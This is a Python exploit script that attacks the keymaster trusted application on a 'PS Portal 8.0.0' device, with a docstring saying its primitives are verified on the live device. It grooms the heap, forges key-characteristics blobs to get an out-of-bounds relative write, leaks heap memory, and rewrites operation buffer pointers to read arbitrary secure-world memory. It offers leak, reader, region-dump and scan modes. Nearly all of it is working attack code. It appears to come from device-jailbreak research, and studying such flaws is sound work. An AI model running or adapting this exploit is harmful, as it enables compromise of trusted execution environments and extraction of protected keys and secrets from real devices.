#!/usr/bin/env python3
"""PS Portal 8.0.0 keymaster64: heap leak -> live operation field
rewrite -> 16-byte arbitrary memory reads through a forged AES UPDATE.

Primitives (all verified on the live Portal):
  * the blob characteristics decoder still lacks a PURPOSE capacity check:
    a forged GET_KEY_CHARACTERISTICS with PURPOSE list
        [0,1,0,0,0,0, V, w0, w1, ...]
    writes w0 at S+0x18+4*V, w1 at +4, ... (32-bit forward relative write).
  * 16 operations can be live at once.  With 13 APPLICATION_ID-holding
    filler keys, then two plain leak-key ops, then the target op (PKCS7),
    finishing the two ops before the target leaves a hole whose front S is
    S = O_target - 0x1140.  Thus V=0x4F8 writes:
        O+0x2B8 (BUF)     = w0
        O+0x2C0 (BUFSIZE) = w1
        O+0x2C8 (BUFLEN)  = w2      (696/704/712, as in the Redmi build)
    and the target's UPDATE encrypts the 16 bytes already buffered at BUF
    before processing its own input.  With {BUF=T, BUFSIZE=16, BUFLEN=16}
    and a 32-byte UPDATE input the answer is 48 bytes: the ECB encryption
    of memory[T:T+16] followed by the encryption of our 32 input bytes.

The leak blob and its raw AES key are provisioned per device at runtime by
kmbootstrap.py; nothing is read from a hardcoded blob/key pair at import.

Usage (host):
    python -I kmportal.py leak
    python -I kmportal.py reader 0x2d1e8d08 [more addresses...]
    python -I kmportal.py auto
"""
import os
import pathlib
import struct
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
if HERE not in sys.path:
    sys.path.insert(0, HERE)
import kmcbor as cb
import kmexploit_stage as st
import kmraw
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

OUT = pathlib.Path(HERE, '..', 'out')
LEAK_BLOB = None
LEAK_KEY = None
MAGIC = bytes.fromhex('851a4b4d4b44')
U, B, P = cb.uint, cb.bstr, cb.param
FILL11 = [0x5D0] * 6 + [0x3F0] * 3 + [0x130, 0xD0]
FILL13 = FILL11 + [0x30, 0x10]
PURPOSE_TAG = bytes.fromhex('1a20000001')
ALGO_TAG = bytes.fromhex('1a10000002')

# operation object fields (relative to the DKMK object user pointer)
OP_PURPOSE = 0x254
OP_MODE = 0x25C
OP_PADDING = 0x264
OP_BUF = 0x2B8
OP_BUFSIZE = 0x2C0
OP_BUFLEN = 0x2C8
OP_S = -0x1140          # S - O for the converged 16-op grooming


def require_blob():
    if not LEAK_BLOB:
        raise RuntimeError('leak blob is not configured; run qhen_kmtb.py bootstrap first')
    return LEAK_BLOB


def require_key():
    if not LEAK_KEY:
        raise RuntimeError('leak key is not configured; run qhen_kmtb.py bootstrap first')
    return LEAK_KEY


def configure(blob, key=None):
    """Install one runtime blob/key pair. Passing key=None clears the old key."""
    global LEAK_BLOB, LEAK_KEY
    if blob is not None and not isinstance(blob, (bytes, bytearray)):
        raise TypeError('leak blob must be bytes')
    if key is not None:
        key = bytes(key)
        if len(key) != 16:
            raise ValueError('leak key must be 16 bytes')
    LEAK_BLOB = bytes(blob) if blob is not None else None
    LEAK_KEY = key


def status(r):
    return struct.unpack_from('<i', r, 0)[0]


def blob_of(r):
    ln = struct.unpack_from('<H', r, 4)[0]
    return r[8:8 + ln]


def outbytes(r):
    b = kmraw.body(r)
    if isinstance(b, list):
        return b''.join(v for k, v in b if k == 36 and isinstance(v, bytes))
    return b''


def data_out(r):
    """all (key, value) of the response body, bytes shown with length only"""
    b = kmraw.body(r)
    if not isinstance(b, list):
        return b
    return [(k, ('<%d bytes>' % len(v)) if isinstance(v, bytes) else v) for k, v in b]


class Session:
    def __init__(self, rsplen=0x4000):
        self.ch = kmraw.Channel(kind='qsee', shm=0x80000, rsplen=rsplen)
        self.handles = []      # ordinary live operations for cleanup
        self.target = None
        self.armed = False
        self.generated_keys = []   # temporary keys to delete after their ops finish
        self.protected_keys = set()

    def close(self):
        try:
            self.ch.close()
        except Exception:
            pass

    def genkey(self, idb=b''):
        ps = [(cb.PURPOSE, U(0)), (cb.PURPOSE, U(1)), (cb.ALGORITHM, U(32)),
              (cb.KEY_SIZE, U(128)), (cb.BLOCK_MODE, U(1)), (cb.PADDING, U(64)),
              (cb.PADDING, U(1)), (cb.NO_AUTH_REQUIRED, U(1))]
        if idb:
            ps.append((cb.APPLICATION_ID, B(idb)))
        r = self.ch.send(st.gen_key(cb, ps))
        s = status(r)
        if s != 0:
            raise RuntimeError('GENERATE_KEY id=%d bytes -> %d' % (len(idb), s))
        blob = blob_of(r)
        if blob:
            self.generated_keys.append(blob)
        return blob

    def begin(self, blob, purpose=0, bm=1, pad=1, extra=()):
        r = self.ch.send(kmraw.begin_req(blob, purpose=purpose, block_mode=bm,
                                        padding=pad, extra=extra))
        s = status(r)
        if s != 0:
            raise RuntimeError('BEGIN purpose=%d bm=%d pad=%d -> %d' % (purpose, bm, pad, s))
        h = kmraw.handle_of(r)
        if not h:
            raise RuntimeError('BEGIN: no handle in response')
        return h

    def finish(self, h, data=b''):
        r = self.ch.send(kmraw.finish_req(h, data))
        return status(r), outbytes(r)

    def update(self, h, data):
        r = self.ch.send(kmraw.update_req(h, data))
        return r

    def forged_getc(self, V, words):
        magic, ver, ts, chdata, tail, k = st.split(cb, require_blob())
        i = chdata.find(PURPOSE_TAG)
        j = chdata.find(ALGO_TAG, i)
        if i < 0 or j < 0:
            raise RuntimeError('PURPOSE/ALGORITHM tag not found in leak blob')
        elems = [0, 1, 0, 0, 0, 0, V] + list(words)
        ch2 = chdata[:i + 5] + cb.array([U(x) for x in elems]) + chdata[j:]
        forged = st.reblob(cb, magic, ver, ts, ch2, tail)
        r = self.ch.send(st.getc(cb, forged))
        return status(r)

    def cleanup(self):
        # if target fields are forged, put them back to zero and switch its
        # padding to none before finishing it
        if self.target is not None:
            h, self.target = self.target, None
            if self.armed:
                try:
                    # 32-bit loop: write both halves of each 64-bit field
                    s1 = self.forged_getc(0x4F8, [0, 0, 0, 0, 0, 0])
                    s2 = self.forged_getc(0x4E3, [1])       # padding := NONE
                    print('cleanup: reset fields statuses %d %d' % (s1, s2))
                except Exception as e:
                    print('cleanup: field reset failed: %s' % e)
                self.armed = False
            try:
                s, out = self.finish(h)
                print('cleanup: FINISH target -> %d, out %d bytes' % (s, len(out)))
            except Exception as e:
                print('cleanup: FINISH target failed: %s' % e)
        for h in reversed(self.handles):
            try:
                s, out = self.finish(h)
                if s != 0:
                    print('cleanup: FINISH %#x -> %d' % (h, s))
            except Exception as e:
                print('cleanup: FINISH %#x failed: %s' % (h, e))
        self.handles = []
        try:
            v = status(self.ch.send(bytes.fromhex('00020000')))
            print('cleanup: GET_VERSION -> %d' % v)
        except Exception as e:
            print('cleanup: GET_VERSION failed: %s' % e)
        try:
            self.delete_generated_keys()
        except Exception as e:
            print('cleanup: DELETE_KEY failed: %s' % e)

    def delete_generated_keys(self):
        """Delete temporary filler/blocker keys created by this Session.

        Keeping the KeyMint key store tidy keeps later heap-grooming layouts
        deterministic across repeated tool runs.  A blob explicitly marked in
        protected_keys (the bootstrap helper key) is kept.
        """
        pending = [b for b in self.generated_keys if b not in self.protected_keys]
        self.generated_keys = [b for b in self.generated_keys if b in self.protected_keys]
        for blob in pending:
            try:
                r = self.ch.send(cb.req(0x210d, cb.map_([(cb.uint(23), cb.bstr(blob))])))
                s = status(r)
                if s != 0:
                    print('cleanup: DELETE_KEY -> %d' % s)
            except Exception as e:
                print('cleanup: DELETE_KEY failed: %s' % e)


def parse_leak(P):
    """Find the window base B without needing the blocker id inside the window.

    Layout (same on Redmi 2023 and Portal 8.0.0):
      * R = offset of the RHPC cipher context in the window.
        q(R+8) = libqsee software-crypto registry pointer.
      * The second cipher context S2 (chunk payload, 0x30 bytes) has
        q(S2) = same registry, q(S2+0x20) = a libqsee code pointer, and
        q(S2+0x28) = absolute address of R = B + R.
    So B = q(S2+0x28) - R.
    """
    q = lambda o: struct.unpack_from('<Q', P, o)[0]
    hits = []
    for o in range(0x10, len(P) - 6, 4):
        if P[o:o + 6] != b'DKMK\x00\x00':
            continue
        chk, pad, flags, size = struct.unpack_from('<HBBI', P, o - 0x10)
        idp, idn = struct.unpack_from('<QQ', P, o + 0x338)
        hits.append((o, size, flags, idp, idn))
    ptrs = []
    for off in range(0, len(P) - 7, 8):
        v = q(off)
        if 0x10000 <= v < 0x100000000 and (v & 0xFFF):
            ptrs.append((off, v))
    R = None
    pos = P.find(b'RHPC')
    while pos >= 0:
        if pos % 8 == 0:
            R = pos
            break
        pos = P.find(b'RHPC', pos + 1)
    if R is None or R + 0x30 > len(P):
        return {'B': None, 'R': None, 'hits': hits, 'ptrs': ptrs}
    REG = q(R + 8)
    info = {'B': None, 'R': R, 'REG': REG, 'S2': None, 'hits': hits, 'ptrs': ptrs}
    # S2 starts at a 0x10-aligned user pointer: header is at S2-0x10
    for s in range(0x10, len(P) - 0x30, 0x10):
        if q(s) == REG and q(s + 0x28) >= 0x10000:
            v = q(s + 0x28)
            B = v - R
            if B > 0 and (B & 0xF) == 0:
                # verify the chunk chain at B using the known window bytes
                if B >= 0:
                    info.update({'B': B, 'S2': s, 'R_addr': v})
                    break
    # validate/print chunk chain if B known
    if info['B'] is not None:
        chunks = []
        off = 0x10
        # the BUF chunk header at B-0x10 is not in the window; first header at B+0x10
        while off + 0x10 <= len(P):
            chk, pad, flags, size, prev = struct.unpack_from('<HBBI I', P, off)
            if size < 0x10 or (size & 0xF) or size > 0x20000:
                break
            chunks.append((off, size, flags, prev))
            off += size
            if flags & 0x80:
                break
        info['chunks'] = chunks
    return info


def run_leak(sess, count=0x800, save_dumps=False):
    """Final 14-op heap leak layout: 11 fillers + 2 plain + target + blocker + Z2.
    Returns (plain, cipher, parsed)."""
    print('=== leak phase ===')
    leak_blob = require_blob()
    fkeys = []
    for i, n in enumerate(FILL11):
        idb = bytes([0x41 + (n & 0xF)]) * n
        fkeys.append((sess.genkey(idb), idb))
    for i in range(11):
        blob, idb = fkeys[i]
        h = sess.begin(blob, 0, 1, 1, extra=(P(cb.APPLICATION_ID, B(idb)),))
        sess.handles.append(h)
    plain13 = [sess.begin(leak_blob, 0, 1, 1) for _ in range(2)]
    sess.handles.extend(plain13)
    target = sess.begin(leak_blob, 0, 1, 64)
    sess.target = target
    print('14 ops live; target handle %#x' % target)
    r = sess.update(target, bytes(range(15)))
    print('target UPDATE 15 -> status %d body %s' % (status(r), data_out(r)))
    if status(r) != 0:
        raise RuntimeError('target UPDATE failed')
    blocker_id = b'B' * 0x39E0
    blocker_blob = sess.genkey(blocker_id)
    blocker = sess.begin(blocker_blob, 0, 1, 1,
                         extra=(P(cb.APPLICATION_ID, B(blocker_id)),))
    sess.handles.append(blocker)
    z2 = sess.begin(leak_blob, 0, 1, 1)
    sess.handles.append(z2)
    print('blocker %#x, Z2 %#x; finishing the two plain ops' % (blocker, z2))
    for h in plain13:
        sess.handles.remove(h)
        s, out = sess.finish(h)
        print('  FINISH plain %#x -> %d' % (h, s))
        if s != 0:
            raise RuntimeError('finish plain op failed')
    sf = sess.forged_getc(0x4FC, [count])
    print('forged GETC (V=0x4FC, count=0x%x) -> status %d' % (count, sf))
    if sf != -33:
        raise RuntimeError('forged GETC status %d (expected -33)' % sf)
    r = sess.ch.send(kmraw.finish_req(target))
    stt = status(r)
    ct = outbytes(r)
    sess.target = None             # target finished
    print('target FINISH -> status %d, ciphertext %d bytes' % (stt, len(ct)))
    if stt != 0 or len(ct) != count + 0x10:
        raise RuntimeError('target FINISH status %d len %d' % (stt, len(ct)))
    # decrypt with a second operation on the same EC B key (purpose=decrypt, none)
    dec = sess.begin(leak_blob, 1, 1, 1)
    r = sess.update(dec, ct)
    pt = outbytes(r)
    sd = status(r)
    print('decrypt UPDATE -> status %d, plaintext %d bytes, body %s' % (sd, len(pt), data_out(r)))
    s, _ = sess.finish(dec)
    print('decrypt FINISH -> %d' % s)
    if sd != 0 or len(pt) != len(ct):
        raise RuntimeError('decrypt failed')
    if save_dumps:
        OUT.mkdir(parents=True, exist_ok=True)
        (OUT / ('leak_cipher_%x.bin' % count)).write_bytes(ct)
        (OUT / ('leak_plain_%x.bin' % count)).write_bytes(pt)
    info = parse_leak(pt)
    if info['B'] is not None:
        print('leak window base B = %#x' % info['B'])
        print('  RHPC at window+%#x, registry %#x; S2 at window+%#x; R addr %#x'
              % (info['R'], info.get('REG', 0), info.get('S2') or 0, info.get('R_addr', 0)))
        for off, size, flags, prev in info.get('chunks', []):
            print('  chunk hdr window+%#x size=%#x flags=%#x prev=%#x' % (off, size, flags, prev))
        print('  DKMK objects: %r' % ([(hex(o), hex(sz), hex(fl), hex(idp), hex(idn))
                                       for o, sz, fl, idp, idn in info['hits']],))
        print('  pointer-like qwords: %s'
              % ' '.join('+%#x=%#x' % x for x in info.get('ptrs', [])[:40]))
    else:
        print('leak: no blocker id copy inside window; DKMK objects at %r'
              % ([(hex(o), hex(sz), hex(fl), hex(idp), hex(idn))
                  for o, sz, fl, idp, idn in info['hits']],))
        print('leak: pointer-like qwords: %s'
              % ' '.join('+%#x=%#x' % x for x in info.get('ptrs', [])[:40]))
    return pt, ct, info


def run_reader(sess, addrs, quiet=False):
    """16-op grooming; turns the target into an arbitrary 16-byte reader.
    Returns list of (addr, plaintext16)."""
    print('=== reader phase ===')
    leak_blob = require_blob()
    key = require_key()
    fkeys = []
    for i, n in enumerate(FILL13):
        idb = bytes([0x41 + (n & 0xF)]) * n
        fkeys.append((sess.genkey(idb), idb))
    ops = []
    for i in range(13):
        blob, idb = fkeys[i]
        h = sess.begin(blob, 0, 1, 1, extra=(P(cb.APPLICATION_ID, B(idb)),))
        sess.handles.append(h)
        ops.append(h)
    pre = [sess.begin(leak_blob, 0, 1, 1) for _ in range(2)]
    sess.handles.extend(pre)
    target = sess.begin(leak_blob, 0, 1, 64)
    sess.target = target
    print('16 ops live; target handle %#x' % target)
    r = sess.update(target, bytes(range(15)))
    print('target UPDATE 15 -> status %d body %s' % (status(r), data_out(r)))
    if status(r) != 0:
        raise RuntimeError('target UPDATE failed')
    for h in pre:
        sess.handles.remove(h)
        s, out = sess.finish(h)
        print('  FINISH pre-op %#x -> %d' % (h, s))
        if s != 0:
            raise RuntimeError('finish pre-op failed')

    # Safe in-run verification of the S-O geometry before writing any pointer:
    # set only BUFLEN=16.  The target's real buffer has 15 input bytes, so the
    # next UPDATE must return 48 bytes whose first block decrypts to those 15
    # known bytes plus one unknown byte.
    sf = sess.forged_getc(0x4FC, [16])
    if sf != -33:
        raise RuntimeError('selftest forged GETC -> %d (expected -33)' % sf)
    probe = bytes([(0x60 + i) & 0xFF for i in range(32)])
    r = sess.update(target, probe)
    stt, out = status(r), outbytes(r)
    if stt != 0 or len(out) != 48:
        raise RuntimeError('selftest UPDATE -> status %d out %d body %s'
                           % (stt, len(out), data_out(r)))
    d = Cipher(algorithms.AES(key), modes.ECB()).decryptor()
    head = d.update(out[:16]) + d.finalize()
    if head[:15] != bytes(range(15)):
        raise RuntimeError('selftest: first block is not ECB(15 known bytes + pad byte): %s' % head.hex())
    e = Cipher(algorithms.AES(key), modes.ECB()).encryptor()
    if out[16:48] != e.update(probe) + e.finalize():
        raise RuntimeError('selftest: input blocks do not encrypt back')
    print('selftest OK: BUFLEN write and UPDATE path work; known 15 bytes = %s, unknown byte=%02x'
          % (head[:15].hex(), head[15]))
    sess.armed = True

    results = []
    for idx, addr in enumerate(addrs):
        # The PURPOSE loop writes 32-bit words every 4 bytes, so each 64-bit
        # operation field needs its low and high halves.  Omitting the zero
        # high halves writes BUFSIZE's low word into BUF's high word and makes
        # the TA read from a wild 64-bit address (previously observed crash).
        lo = addr & 0xFFFFFFFF
        hi = (addr >> 32) & 0xFFFFFFFF
        if hi:
            raise RuntimeError('address %#x above 4GB not supported by this 32-bit primitive' % addr)
        words = [lo, hi, 16, 0, 16, 0]
        sf = sess.forged_getc(0x4F8, words)
        sess.armed = True
        if sf != -33:
            raise RuntimeError('forged GETC (BUF=%#x) -> %d (expected -33)' % (addr, sf))
        # 32 bytes input: two complete blocks, nothing left in the buffer.
        inp = bytes([(0xA0 + i) & 0xFF for i in range(32)])
        r = sess.update(target, inp)
        ss = status(r)
        out = outbytes(r)
        bod = kmraw.body(r)
        if idx == 0:
            print('read #%d addr=%#x UPDATE -> status %d, body %s' % (idx, addr, ss, data_out(r)))
        if ss != 0 or len(out) != 48:
            raise RuntimeError('read UPDATE addr=%#x -> status %d out %d (body %s)'
                               % (addr, ss, len(out), data_out(r)))
        d = Cipher(algorithms.AES(key), modes.ECB()).decryptor()
        mem = d.update(out[:16]) + d.finalize()
        # self-check: blocks 2/3 must be ECB(input)
        e = Cipher(algorithms.AES(key), modes.ECB()).encryptor()
        want = e.update(inp) + e.finalize()
        if out[16:48] != want:
            raise RuntimeError('self-check failed: blocks 2/3 are not ECB(input)')
        results.append((addr, mem))
        if (not quiet) or idx < 2 or idx == len(addrs) - 1 or idx % 256 == 0:
            print('  read[%02d] %#010x: %s' % (idx, addr, mem.hex()))
        if quiet and (idx + 1) % 256 == 0:
            print('  ... %d/%d reads' % (idx + 1, len(addrs)))
    return results


def main(argv):
    mode = argv[1] if len(argv) > 1 else 'auto'
    try:
        import kmbootstrap as kb
        pair = kb.load_saved_pair(OUT)
    except Exception as e:
        raise SystemExit('cannot load leak blob/key pair from %s: %s' % (OUT, e))
    if pair is None:
        raise SystemExit('missing leak blob/key pair in %s; run qhen_kmtb.py bootstrap first' % OUT)
    configure(pair[0], pair[1])
    # The leak phase returns the whole over-read window in one response and
    # needs a large response buffer.  reader/region/scan responses are < 128
    # bytes; using a small buffer cuts the hex traffic over adb by ~64x and
    # makes long scans dramatically faster.
    if mode in ('leak', 'auto'):
        rsplen = 0x4000
    else:
        rsplen = 0x200
    sess = Session(rsplen=rsplen)
    try:
        try:
            print('GET_VERSION before: %d' % status(sess.ch.send(bytes.fromhex('00020000'))))
        except Exception as e:
            print('GET_VERSION before failed: %s' % e)
        if mode == 'leak':
            count = int(argv[2], 0) if len(argv) > 2 else 0x800
            run_leak(sess, count, save_dumps=True)
        elif mode == 'reader':
            addrs = [int(x, 0) for x in argv[2:]]
            if not addrs:
                raise SystemExit('reader needs at least one address')
            run_reader(sess, addrs)
        elif mode == 'region':
            if len(argv) < 4:
                raise SystemExit('region needs BASE SIZE')
            base, size = int(argv[2], 0), int(argv[3], 0)
            addrs = [base + i for i in range(0, size, 16)]
            results = run_reader(sess, addrs)
            out = pathlib.Path(OUT, 'region_%x_%x.bin' % (base, size))
            out.write_bytes(b''.join(m for _, m in results))
            print('saved %d bytes to %s' % (len(results) * 16, out))
        elif mode == 'scan':
            if len(argv) < 5:
                raise SystemExit('scan needs START END HEXPATTERN')
            start, end = int(argv[2], 0), int(argv[3], 0)
            pat = bytes.fromhex(argv[4])
            addrs = list(range(start, end, 16))
            results = run_reader(sess, addrs, quiet=True)
            blob = b''.join(m for _, m in results)
            print('scan %#x..%#x (%d bytes) for %s' % (start, end, len(blob), pat.hex()))
            pos = blob.find(pat)
            while pos >= 0:
                # translate byte position to address; account for block order
                blk = pos // 16
                inblk = pos % 16
                print('  HIT addr %#x (block %d +%d)' % (start + blk * 16 + inblk, blk, inblk))
                pos = blob.find(pat, pos + 1)
            pathlib.Path(OUT, 'scan_%x_%x.bin' % (start, end - start)).write_bytes(blob)
        elif mode == 'auto':
            pt, ct, info = run_leak(sess, save_dumps=True)
            # clean the first pass before the second grooming pass
            sess.cleanup()
            addrs = [0x2d1e8d08, 0x2d1e8d08 + 16, info['B'], info['B'] + 0x40]
            run_reader(sess, addrs)
        else:
            raise SystemExit('unknown mode %r' % mode)
    finally:
        sess.cleanup()
        sess.close()


if __name__ == '__main__':
    main(sys.argv)
